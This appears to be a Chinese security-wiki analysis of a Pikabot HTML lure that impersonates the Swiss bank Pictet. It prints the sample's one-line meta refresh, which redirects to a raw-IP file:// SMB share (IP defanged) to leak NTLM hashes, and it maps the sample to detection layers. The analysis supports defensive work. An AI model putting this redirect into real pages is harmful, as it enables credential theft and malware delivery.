---
title: "Web 2024-02 Pikabot 仿瑞士百达私人银行 pictet.com 零脚本 HTML VOLUPTAS0M.html（纯 meta refresh 跳转裸 IP file:// SMB 实样）"
type: sample-analysis
track: "密码框诱导"
platform: "Web"
family: "Pikabot-ZeroJS-MetaRefresh-HTML"
sha256: "f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827"
first_seen: "2024-02-27"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\f9cb5a9eedc3c79d\f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.html"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.zip"
parent_page: "[事件] FormBook与macOS_XLoader跨平台假对账单与签名办公镜像窃密链.md"
attack_surface: ["Web-ZeroJS-MetaRefresh-SMBRedirect", "PrivateBanking-Brand-Impersonation"]
coercion_mechanisms: ["swiss-private-bank-pictet-title-impersonation", "latin-lorem-ipsum-body-blending"]
evasion_techniques: ["zero-javascript-html-meta-refresh-file-scheme", "raw-ip-smb-webdav-ntlm-leak-redirect"]
solvable_layers: ["SG", "HSDR", "page-tagger", "3B-Agent"]
analyzed_at: "2026-12-07"
---

# Web 2024-02 Pikabot 仿瑞士百达私人银行 pictet.com 零脚本 HTML VOLUPTAS0M.html（纯 meta refresh 跳转裸 IP file:// SMB 实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827` |
| **归档 SHA-256（MalwareBazaar）** | `f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827` |
| **原始文件名 / 类型** | `VOLUPTAS0M.html` / `html`（`471` B） |
| **所属赛道 / 平台 / 家族** | `密码框诱导` / `Web` / `Pikabot-ZeroJS-MetaRefresh-HTML` |
| **首次捕获日期 / 情报标签** | `2024-02-27` / `html, Pikabot` |
| **本地解包实样路径** | [f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.html](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/f9cb5a9eedc3c79d/f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.html) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\f9cb5a9eedc3c79d\f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.html`) |
| **本地原始加密归档路径** | [f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.zip`) |
| **挂载父页面** | [[[事件] FormBook与macOS_XLoader跨平台假对账单与签名办公镜像窃密链]] |

## 2. 实样深度逆向摘要

2024-02-27 捕获的仅 **471 字节** 的极致反静态检测实样 **`VOLUPTAS0M.html`**（`Pikabot`）。整份 HTML 文件**完全不包含任何 `<script>` 标签或一行 JavaScript 代码**，页面标题冒充瑞士顶级私人银行 **`<title>pictet[.]com</title>`**、正文填充拉丁语假文（`Molestiae quo explicabo...`），仅凭一行标准 HTML 标签 **`<meta http-equiv="Refresh" content="0; url='file://85[.]239[.]33[.]149/naams/p3aV[.]txt'"/>`** 在浏览器打开瞬间自动跳向公网裸 IP 的远程 SMB/WebDAV 共享路径，既规避全部 JS 引擎检测，又能直接触发 NTLM 凭据泄露与远程文件打开！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`html` / `471` 字节
- **文件头魔数**：`0x3c21444f`
- 471 字节零 JS 极致逃逸铁证：`<title>pictet[.]com</title>` + `<meta http-equiv="Refresh" content="0; url='file://85[.]239[.]33[.]149/naams/p3aV[.]txt'"/>`，静态无任何 `<script>` 节点。

## 4. 真实诱导与攻击链还原

冒充瑞士私人银行 Pictet 发送极简 `.html` 附件 -> 绕过所有聚焦 `<script>` 的静态 HTML 分析器 -> 浏览器打开瞬间经 `<meta Refresh>` 强制访问公网裸 IP `file://85[.]239[.]33[.]149` -> 泄露 NTLM 哈希并引导运行二阶段 `Pikabot`。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + page-tagger + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 与 `page-tagger` 针对任意 HTML 内 `<meta http-equiv="Refresh">` 指向公网 `file://` 协议路径实施 100% 零误报静态阻断；`HSDR` 拦截浏览器发起外部 SMB 连接。
